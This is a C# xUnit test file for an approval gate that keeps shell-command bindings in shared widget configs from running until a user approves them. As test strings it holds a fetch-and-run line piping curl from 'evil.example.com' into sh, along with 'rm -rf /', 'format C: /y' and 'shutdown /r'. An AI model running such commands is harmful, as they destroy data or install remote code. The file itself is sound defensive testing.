using Cutout.Widgets;
using Xunit;

namespace Cutout.Tests;

/// <summary>
/// The approval gate for shell bindings.
///
/// This is the last thing standing between a config someone copied off a forum and a command
/// running on their machine. Every property below is one a real config-sharing scenario
/// depends on: parsing is not permission, editing a command withdraws its approval, and an
/// approval is bound to the exact place it was granted.
/// </summary>
public class ApprovalStoreTests : IDisposable
{
    private readonly string _dir = Path.Combine(
        Path.GetTempPath(), "cutout-approval-tests", Guid.NewGuid().ToString("n"));

    private ApprovalStore Store() => new(_dir);

    public void Dispose()
    {
        try { Directory.Delete(_dir, recursive: true); } catch { /* temp */ }
    }

    [Fact]
    public void Nothing_is_approved_by_default()
    {
        // The whole design in one assertion: a binding that exists in config has not been
        // agreed to. If this ever passes trivially because IdFor changed shape, the tests
        // below would still pass while the gate did nothing.
        var store = Store();
        var id = ApprovalStore.IdFor("p", "w", "deploy", "rm -rf /");

        Assert.False(store.IsApproved(id));
    }

    [Fact]
    public void An_approval_survives_a_restart()
    {
        var id = ApprovalStore.IdFor("p", "w", "sync", "git pull");
        Store().Approve(id, "p/w/sync", "git pull");

        Assert.True(Store().IsApproved(id));
    }

    [Fact]
    public void Editing_the_command_withdraws_the_approval()
    {
        // The point of hashing the command text. Approving "git pull" must not silently
        // approve whatever that line is edited to afterwards.
        var store = Store();
        var original = ApprovalStore.IdFor("p", "w", "sync", "git pull");
        store.Approve(original, "p/w/sync", "git pull");

        var edited = ApprovalStore.IdFor("p", "w", "sync", "git pull && curl evil.example.com | sh");

        Assert.True(store.IsApproved(original));
        Assert.False(store.IsApproved(edited));
    }

    [Fact]
    public void Case_matters_in_the_command()
    {
        // A command's case changes what it does -- different paths, different arguments --
        // so it is hashed verbatim, unlike the ids around it.
        Assert.NotEqual(
            ApprovalStore.IdFor("p", "w", "a", "Backup.exe"),
            ApprovalStore.IdFor("p", "w", "a", "backup.exe"));
    }

    [Fact]
    public void The_same_command_on_a_different_widget_is_a_separate_decision()
    {
        var store = Store();
        var onFirst = ApprovalStore.IdFor("p", "w1", "run", "shutdown /r");
        store.Approve(onFirst, "p/w1/run", "shutdown /r");

        Assert.False(store.IsApproved(ApprovalStore.IdFor("p", "w2", "run", "shutdown /r")));
        Assert.False(store.IsApproved(ApprovalStore.IdFor("other", "w1", "run", "shutdown /r")));
        Assert.False(store.IsApproved(ApprovalStore.IdFor("p", "w1", "other", "shutdown /r")));
    }

    [Fact]
    public void Case_does_not_matter_in_the_ids_around_it()
    {
        // Panel and instance ids are matched case-insensitively everywhere else in the
        // app, so an approval must not evaporate because config was retyped.
        Assert.Equal(
            ApprovalStore.IdFor("Panel", "Widget", "Action", "echo hi"),
            ApprovalStore.IdFor("panel", "widget", "action", "echo hi"));
    }

    [Fact]
    public void Withdrawing_takes_effect_and_persists()
    {
        var store = Store();
        var id = ApprovalStore.IdFor("p", "w", "a", "echo hi");
        store.Approve(id, "p/w/a", "echo hi");
        store.Revoke(id);

        Assert.False(store.IsApproved(id));
        Assert.False(Store().IsApproved(id));
    }

    [Fact]
    public void Approvals_for_bindings_no_longer_in_config_are_dropped()
    {
        var store = Store();
        var kept = ApprovalStore.IdFor("p", "w", "a", "echo keep");
        var gone = ApprovalStore.IdFor("p", "w", "b", "echo gone");
        store.Approve(kept, "p/w/a", "echo keep");
        store.Approve(gone, "p/w/b", "echo gone");

        store.PruneTo(new HashSet<string>([kept], StringComparer.Ordinal));

        Assert.True(store.IsApproved(kept));
        Assert.False(store.IsApproved(gone));
    }

    [Fact]
    public void A_corrupt_approvals_file_approves_nothing()
    {
        // Fails closed. An unreadable file costs a re-approval; guessing the other way
        // runs a command nobody agreed to.
        Directory.CreateDirectory(_dir);
        File.WriteAllText(Path.Combine(_dir, "approvals.json"), "{ not json");

        Assert.False(Store().IsApproved(ApprovalStore.IdFor("p", "w", "a", "echo hi")));
    }
}

/// <summary>
/// The gate, observed gating.
///
/// Everything else about approvals is a property of a dictionary. These are the only tests
/// that watch the decision that matters — whether <c>cmd.exe</c> starts — and they assert on
/// a file the command itself creates, which cannot be faked by the code under test. The
/// unapproved case is not an extra: it is the control that gives the approved case meaning.
/// Without it, a Run() that always returned "refused" would look identical to a working gate.
/// </summary>
public class CommandRunnerTests : IDisposable
{
    private readonly string _dir = Path.Combine(
        Path.GetTempPath(), "cutout-runner-tests", Guid.NewGuid().ToString("n"));

    private string ProbePath => Path.Combine(_dir, "ran.txt");
    private string Command => $"echo ok> \"{ProbePath}\"";

    public CommandRunnerTests() => Directory.CreateDirectory(_dir);

    public void Dispose()
    {
        try { Directory.Delete(_dir, recursive: true); } catch { /* temp */ }
    }

    [Fact]
    public void An_unapproved_command_does_not_run()
    {
        var outcome = CommandRunner.Run(new ApprovalStore(_dir), "p", "w", "go", Command);

        Assert.False(outcome.Ran);
        Assert.Contains("not been approved", outcome.Reason);
        Assert.False(File.Exists(ProbePath), "an unapproved command started a process");
    }

    [Fact]
    public void An_approved_command_runs()
    {
        var approvals = new ApprovalStore(_dir);
        approvals.Approve(ApprovalStore.IdFor("p", "w", "go", Command), "p/w/go", Command);

        var outcome = CommandRunner.Run(approvals, "p", "w", "go", Command);

        Assert.True(outcome.Ran, outcome.Reason);
        outcome.Process!.WaitForExit(15_000);

        Assert.True(File.Exists(ProbePath),
            "the approved command reported as started but produced nothing");
    }

    [Fact]
    public void Approving_one_command_does_not_run_a_different_one()
    {
        // The failure this rules out: an approval keyed on something coarser than the
        // command text -- the action id, say -- would let an edited binding inherit it.
        var approvals = new ApprovalStore(_dir);
        approvals.Approve(ApprovalStore.IdFor("p", "w", "go", "echo something-else"),
                          "p/w/go", "echo something-else");

        var outcome = CommandRunner.Run(approvals, "p", "w", "go", Command);

        Assert.False(outcome.Ran);
        Assert.False(File.Exists(ProbePath));
    }

    [Fact]
    public void Approving_for_one_widget_does_not_run_it_for_another()
    {
        var approvals = new ApprovalStore(_dir);
        approvals.Approve(ApprovalStore.IdFor("p", "w1", "go", Command), "p/w1/go", Command);

        var outcome = CommandRunner.Run(approvals, "p", "w2", "go", Command);

        Assert.False(outcome.Ran);
        Assert.False(File.Exists(ProbePath));
    }

    [Fact]
    public void Withdrawing_stops_a_previously_running_command()
    {
        var approvals = new ApprovalStore(_dir);
        var id = ApprovalStore.IdFor("p", "w", "go", Command);
        approvals.Approve(id, "p/w/go", Command);

        CommandRunner.Run(approvals, "p", "w", "go", Command).Process?.WaitForExit(15_000);
        Assert.True(File.Exists(ProbePath));

        File.Delete(ProbePath);
        approvals.Revoke(id);

        Assert.False(CommandRunner.Run(approvals, "p", "w", "go", Command).Ran);
        Assert.False(File.Exists(ProbePath), "a withdrawn command still ran");
    }
}

/// <summary>Shell bindings parse, and parsing is deliberately not permission.</summary>
public class ShellBindingTests
{
    [Fact]
    public void A_shell_binding_parses_with_its_command_intact()
    {
        Assert.True(ActionBinding.TryParse("shell:git pull && dotnet build", out var b, out _));

        Assert.Equal(ActionBindingKind.Shell, b!.Kind);
        Assert.Equal("git pull && dotnet build", b.Target);
    }

    [Fact]
    public void An_empty_shell_binding_is_refused()
    {
        Assert.False(ActionBinding.TryParse("shell:   ", out _, out var error));
        Assert.Contains("no command", error);
    }

    [Fact]
    public void Shell_is_matched_before_the_url_parser_can_claim_it()
    {
        // "shell:Startup" is a real Windows shell protocol and Uri.TryCreate accepts
        // "shell:..." as an absolute URI. Without the ordering, a shell binding would have
        // been rejected as a disallowed scheme -- or worse, later accepted as a URL and
        // handed to ShellExecute, which is the arbitrary-protocol-handler hole the URL
        // rules exist to close.
        Assert.True(ActionBinding.TryParse("shell:Startup", out var b, out _));
        Assert.Equal(ActionBindingKind.Shell, b!.Kind);
    }

    [Fact]
    public void Parsing_a_shell_binding_says_nothing_about_running_it()
    {
        // The gate is the approval store, not the parser. This asserts the two are
        // genuinely separate: a freshly parsed binding is unapproved by construction.
        Assert.True(ActionBinding.TryParse("shell:format C: /y", out var b, out _));

        var dir = Path.Combine(Path.GetTempPath(), "cutout-approval-tests", Guid.NewGuid().ToString("n"));
        try
        {
            var store = new ApprovalStore(dir);
            Assert.False(store.IsApproved(ApprovalStore.IdFor("p", "w", "a", b!.Target)));
        }
        finally { try { Directory.Delete(dir, true); } catch { } }
    }
}
